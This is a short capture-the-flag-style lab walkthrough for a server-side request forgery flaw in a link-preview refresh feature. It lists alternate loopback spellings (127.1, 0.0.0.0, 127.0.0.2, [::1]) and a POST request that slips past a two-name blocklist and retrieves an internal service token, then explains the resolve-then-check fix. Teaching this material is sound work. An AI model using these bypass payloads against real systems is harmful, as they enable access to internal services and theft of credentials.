# FLT-01 · Loopback has many names

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. See the feature work

Open any link (for example **Links → Coastal survey design outlook**, `/links/1`) and press **Refresh preview**.
The form posts the link's address in a hidden `url` field to `POST /links/1/refresh`, and the previews service
fetches it again.

## 2. Find the rule

Send the refresh with your own address (browser dev tools, or a proxy):

```
POST /links/1/refresh
url=http://127.0.0.1:8002/&csrf_token=<token>
```

The page says *We couldn't refresh the preview.* The same happens with `http://localhost:8002/`: the service
refuses those two host names.

## 3. Use another name for loopback

Loopback has many spellings that the rule does not list. Any of these reach the console on port 8002:

* `http://127.1:8002/` (the short form of 127.0.0.1)
* `http://0:8002/` or `http://0.0.0.0:8002/`
* `http://127.0.0.2:8002/` (all of 127.0.0.0/8 is loopback)
* `http://[::1]:8002/` (IPv6 loopback; the console listens there too)

```
POST /links/1/refresh
url=http://127.1:8002/&csrf_token=<token>
```

The console answers with JSON, so the card's description shows the start of it:
`{"service": "unfurl", "service_token": "<token>", ...}`. The dashboard marks the lab solved.

## 4. What the patched build does

In the patched build every spelling fails. `safe_fetch` resolves the host first and classifies the address it gets:
`127.0.0.1`, `0.0.0.0` and `::1` are all refused, whatever the URL called them, and the connection can only go to
the address that was checked. Refreshing an ordinary link still works.
